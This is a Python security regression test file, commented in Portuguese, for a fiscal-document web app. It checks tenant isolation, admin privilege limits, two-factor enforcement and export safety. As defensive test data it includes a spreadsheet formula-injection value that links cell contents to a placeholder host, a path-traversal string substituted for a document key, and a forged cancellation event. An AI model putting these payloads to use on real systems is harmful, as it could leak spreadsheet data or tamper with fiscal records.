"""Regressões da revisão de segurança."""

import datetime as dt
import io

from openpyxl import load_workbook
from sqlalchemy import select

from synote.fiscal import chave as ch
from synote.fiscal.simulador import _nfe_xml
from synote.models import Alerta, Documento, Empresa, Evento, Usuario
from synote.services import exportacao, ingestao
from tests.test_web import SENHA, _entrar, _escritorio, _token, _usuario, web  # noqa: F401


def _xml(e, numero, emit_nome="FORNECEDOR SA"):
    k = ch.montar("SE", "2612", "45997418000153", "55", 1, numero, "1", 20000000 + numero)
    return k, _nfe_xml(k, ("45997418000153", emit_nome, "SE"), e.documento, e.razao_social, e.uf, 100.0,
                       dt.datetime.now(dt.timezone.utc))


def test_admin_restrito_nao_amplia_o_proprio_acesso(web, db):
    t, _, e1 = _escritorio(db, "Um", "dono@um.com.br", "11222333000181")
    e2 = Empresa(tenant_id=t.id, documento="11444777000161", razao_social="OUTRA LTDA", uf="SE")
    db.add(e2)
    db.commit()
    _usuario(db, t, "adm@um.com.br", "admin", empresas=[e1.id])
    db.commit()
    _entrar(web, "adm@um.com.br")
    assert web.get(f"/empresas/{e2.id}").status_code == 404
    r = web.post("/usuarios", data={"_csrf": _token(web), "nome": "Laranja", "email": "laranja@um.com.br",
                                    "papel": "operador", "empresas": [str(e2.id)]})
    assert r.status_code == 200
    novo = db.scalar(select(Usuario).where(Usuario.email == "laranja@um.com.br"))
    assert novo.restringe_empresas and [ue.empresa_id for ue in novo.empresas_permitidas] == []
    # chave de API do escritório inteiro também é negada
    assert web.post("/integracoes/chaves", data={"_csrf": _token(web), "nome": "x"}).status_code == 403
    # não mexe em quem tem acesso a todas as empresas
    dono = db.scalar(select(Usuario).where(Usuario.email == "dono@um.com.br"))
    assert web.post(f"/usuarios/{dono.id}", data={"_csrf": _token(web), "acao": "link"}).status_code == 403


def test_usuario_restrito_nao_ve_avisos_nem_grava_em_outra_empresa(web, db):
    t, _, e1 = _escritorio(db, "Um", "dono@um.com.br", "11222333000181")
    e2 = Empresa(tenant_id=t.id, documento="11444777000161", razao_social="SEGREDO DOIS LTDA", uf="SE")
    db.add(e2)
    db.flush()
    db.add(Alerta(tenant_id=t.id, empresa_id=e2.id, tipo="certificado", chave_unica="x:1", severidade="aviso",
                  mensagem="SEGREDO DOIS LTDA está sem certificado digital válido"))
    _usuario(db, t, "op@um.com.br", "operador", empresas=[e1.id])
    db.commit()
    _entrar(web, "op@um.com.br")
    assert "SEGREDO DOIS" not in web.get("/").text
    _, xml2 = _xml(e2, 900)
    r = web.post("/notas/enviar", data={"_csrf": _token(web)}, files={"arquivos": ("n.xml", xml2, "text/xml")})
    assert r.status_code == 200
    assert db.scalar(select(Documento.id).where(Documento.empresa_id == e2.id)) is None


def test_planilha_nao_vira_formula(db):
    t, _, e = _escritorio(db, "Um", "dono@um.com.br", "11222333000181")
    k, xml = _xml(e, 901, emit_nome='=HYPERLINK("http://exemplo.invalid/?"&amp;A1,"abrir")')
    assert ingestao.registrar_xml(db, t.id, xml, "upload").novos == 1
    db.commit()
    docs = list(db.scalars(select(Documento).where(Documento.chave == k)))
    for gerar in (exportacao.excel_documentos, exportacao.excel_itens):
        ws = load_workbook(io.BytesIO(gerar(db, docs))).active
        celulas = [c for linha in ws.iter_rows(min_row=2) for c in linha]
        assert all(c.data_type != "f" for c in celulas)
        assert any(isinstance(c.value, str) and c.value.startswith("'=HYPERLINK") for c in celulas)


def test_chave_e_evento_forjados_sao_recusados(db):
    t, _, e = _escritorio(db, "Um", "dono@um.com.br", "11222333000181")
    k, xml = _xml(e, 902)
    ruim = xml.replace(k.encode(), b'../../../x";y=')
    r = ingestao.registrar_xml(db, t.id, ruim, "upload")
    assert r.novos == 0 and r.erros
    assert ingestao.registrar_xml(db, t.id, xml, "upload").novos == 1
    # cancelamento enviado por arquivo, sem protocolo da SEFAZ, fica guardado mas não cancela a nota
    ev = (f'<evento xmlns="http://www.portalfiscal.inf.br/nfe" versao="1.00"><infEvento Id="ID110111{k}01">'
          f"<cOrgao>28</cOrgao><tpAmb>1</tpAmb><CNPJ>45997418000153</CNPJ><chNFe>{k}</chNFe>"
          f"<dhEvento>2026-12-05T10:00:00-03:00</dhEvento><tpEvento>110111</tpEvento><nSeqEvento>1</nSeqEvento>"
          f'<verEvento>1.00</verEvento><detEvento versao="1.00"><descEvento>Cancelamento</descEvento>'
          f"<nProt>1</nProt><xJust>teste de cancelamento forjado</xJust></detEvento></infEvento></evento>").encode()
    r = ingestao.registrar_xml(db, t.id, ev, "upload")
    db.commit()
    doc = db.scalar(select(Documento).where(Documento.chave == k))
    assert doc.situacao != "cancelada"
    if r.eventos:
        assert db.scalar(select(Evento.id).where(Evento.chave == k)) is not None


def test_novo_dono_nao_alcanca_o_administrador_da_instalacao(web, db):
    t, dono, _ = _escritorio(db, "Um", "dono@um.com.br", "11222333000181", superadmin=True)
    novo = _usuario(db, t, "novo@um.com.br", "admin")
    novo.papel, dono.papel = "dono", "admin"
    db.commit()
    _entrar(web, "novo@um.com.br")
    for acao in ("link", "excluir", "salvar"):
        r = web.post(f"/usuarios/{dono.id}", data={"_csrf": _token(web), "acao": acao, "nome": "X", "papel": "leitor"})
        assert r.status_code == 403
    db.expire_all()
    assert db.get(Usuario, dono.id).superadmin


def test_dono_exige_duas_etapas_de_todos(web, db):
    from synote.models import Tenant

    t, _, _ = _escritorio(db, "Um", "dono@um.com.br", "11222333000181")
    _usuario(db, t, "adm@um.com.br", "admin")
    db.commit()
    _entrar(web, "adm@um.com.br")
    assert web.post("/usuarios/duas-etapas", data={"_csrf": _token(web), "exigir": "1"}).status_code == 403
    web.cookies.clear()
    _entrar(web, "dono@um.com.br")
    assert "Exigir duas etapas de todos" in web.get("/usuarios").text
    assert web.post("/usuarios/duas-etapas", data={"_csrf": _token(web), "exigir": "1"}).status_code == 303
    db.expire_all()
    assert db.get(Tenant, t.id).exigir_2fa
    # quem ainda não ativou é levado para a tela de ativação
    r = web.get("/notas")
    assert r.status_code == 303 and "/conta/seguranca" in r.headers["location"]
